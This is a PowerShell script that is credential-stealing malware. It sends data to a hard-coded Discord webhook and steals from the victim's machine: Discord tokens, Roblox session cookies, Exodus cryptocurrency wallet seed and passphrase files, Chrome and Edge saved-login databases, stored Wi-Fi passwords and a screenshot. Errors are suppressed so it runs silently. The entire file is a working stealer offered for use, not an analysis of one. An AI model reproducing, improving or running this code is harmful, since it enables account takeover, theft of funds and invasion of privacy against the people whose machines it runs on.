# s.ps1 - stable version
$Webhook = "https://discord.com/api/webhooks/1587587113300529223/A6XYzoBFQ7FqwEQtlHAVpfmdqHaq7P1aYQGP5nQx5NXx0s3Z-QRpn-P6RyCnVDogcA2Z"

function Send-Webhook {
    param([string]$Content, [string]$FilePath = $null)
    try {
        if ($FilePath -and (Test-Path $FilePath)) {
            $form = @{ content = $Content; file = Get-Item -Path $FilePath }
            Invoke-RestMethod -Uri $Webhook -Method Post -Form $form -ErrorAction SilentlyContinue | Out-Null
        } else {
            $payload = @{ content = $Content } | ConvertTo-Json
            Invoke-RestMethod -Uri $Webhook -Method Post -Body $payload -ContentType "application/json" -ErrorAction SilentlyContinue | Out-Null
        }
    } catch {}
    Start-Sleep -Milliseconds 600   # avoid rate limit
}

# ---------- System ----------
try { $ip = (Invoke-RestMethod -Uri "https://api.ipify.org" -TimeoutSec 5 -ErrorAction SilentlyContinue) } catch { $ip = "N/A" }
Send-Webhook "**New Hit**`nUser: $env:USERNAME`nPC: $env:COMPUTERNAME`nIP: $ip"

# ---------- Discord ----------
$discordPaths = @(
    "$env:APPDATA\discord\Local Storage\leveldb",
    "$env:APPDATA\discordcanary\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb"
)
$tokens = [System.Collections.Generic.HashSet[string]]::new()
foreach ($path in $discordPaths) {
    if (Test-Path $path) {
        Get-ChildItem "$path\*.ldb","$path\*.log" -ErrorAction SilentlyContinue | ForEach-Object {
            try {
                $content = [System.IO.File]::ReadAllText($_.FullName)
                [regex]::Matches($content, "(?:[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84})") | ForEach-Object {
                    [void]$tokens.Add($_.Value)
                }
            } catch {}
        }
    }
}
if ($tokens.Count -gt 0) { Send-Webhook ("**Discord Tokens**`n" + ($tokens -join "`n")) }

# ---------- Roblox (fast + clean) ----------
$robloxHits = [System.Collections.Generic.HashSet[string]]::new()
$robloxTargets = @(
    "$env:LOCALAPPDATA\Roblox",
    "$env:APPDATA\Roblox",
    "$env:LOCALAPPDATA\Google\Chrome\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default\Local Storage\leveldb",
    "$env:LOCALAPPDATA\BraveSoftware\Brave-Browser\User Data\Default\Local Storage\leveldb"
)

foreach ($path in $robloxTargets) {
    if (-not (Test-Path $path)) { continue }
    Get-ChildItem $path -Recurse -File -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 5MB } | ForEach-Object {
        try {
            $raw = [System.IO.File]::ReadAllText($_.FullName)
            [regex]::Matches($raw, "(_\|WARNING:-DO-NOT-SHARE-THIS\.\.--Sharing-this-will-allow-someone-to-log-in-as-you-and-to-steal-your-ROBUX-and-items\.\|[A-Za-z0-9\+/=]{80,})") | ForEach-Object {
                [void]$robloxHits.Add($_.Value)
            }
        } catch {}
    }
}

if ($robloxHits.Count -gt 0) {
    Send-Webhook ("**Roblox Cookie**`n" + ($robloxHits -join "`n`n"))
} else {
    Send-Webhook "**Roblox**`nNo cookie found"
}

# ---------- Exodus (only important files) ----------
$exodus = "$env:APPDATA\Exodus"
if (Test-Path $exodus) {
    Send-Webhook "**Exodus found**"
    $importantFiles = @(
        "$exodus\exodus.wallet\seed.seco",
        "$exodus\exodus.wallet\storage.seco",
        "$exodus\exodus.wallet\passphrase.json",
        "$exodus\exodus.wallet\seed.json"
    )
    foreach ($f in $importantFiles) {
        if (Test-Path $f) {
            Send-Webhook "Exodus: $(Split-Path $f -Leaf)" $f
        }
    }
    # also grab any other small .seco / .json
    Get-ChildItem "$exodus\exodus.wallet" -File -ErrorAction SilentlyContinue | Where-Object { $_.Length -lt 1MB } | ForEach-Object {
        Send-Webhook "Exodus extra: $($_.Name)" $_.FullName
    }
} else {
    Send-Webhook "**Exodus**`nNot found"
}

# ---------- Browser Login Data ----------
$browsers = @(
    @{n="Chrome"; p="$env:LOCALAPPDATA\Google\Chrome\User Data\Default"},
    @{n="Edge";   p="$env:LOCALAPPDATA\Microsoft\Edge\User Data\Default"}
)
foreach ($b in $browsers) {
    $login = Join-Path $b.p "Login Data"
    if (Test-Path $login) {
        $tmp = "$env:TEMP\$($b.n)_LoginData"
        try {
            Copy-Item $login $tmp -Force
            Send-Webhook "**$($b.n) Login Data**" $tmp
            Remove-Item $tmp -Force -ErrorAction SilentlyContinue
        } catch {}
    }
}

# ---------- Wi-Fi ----------
$wifi = netsh wlan show profiles 2>$null | Select-String "All User Profile\s+:\s+(.+)" | ForEach-Object {
    $name = $_.Matches.Groups[1].Value.Trim()
    $pass = (netsh wlan show profile name="$name" key=clear 2>$null | Select-String "Key Content\s+:\s+(.+)").Matches.Groups[1].Value
    if ($pass) { "$name : $pass" }
}
if ($wifi) { Send-Webhook ("**Wi-Fi**`n" + ($wifi -join "`n")) }

# ---------- Screenshot ----------
try {
    Add-Type -AssemblyName System.Windows.Forms,System.Drawing
    $screen = [System.Windows.Forms.Screen]::PrimaryScreen.Bounds
    $bmp = New-Object System.Drawing.Bitmap $screen.Width, $screen.Height
    $g = [System.Drawing.Graphics]::FromImage($bmp)
    $g.CopyFromScreen($screen.Location, [System.Drawing.Point]::Empty, $screen.Size)
    $shot = "$env:TEMP\s_$(Get-Random).png"
    $bmp.Save($shot, [System.Drawing.Imaging.ImageFormat]::Png)
    Send-Webhook "**Screenshot**" $shot
    Remove-Item $shot -Force -ErrorAction SilentlyContinue
} catch {}

Send-Webhook "**Collection finished**"
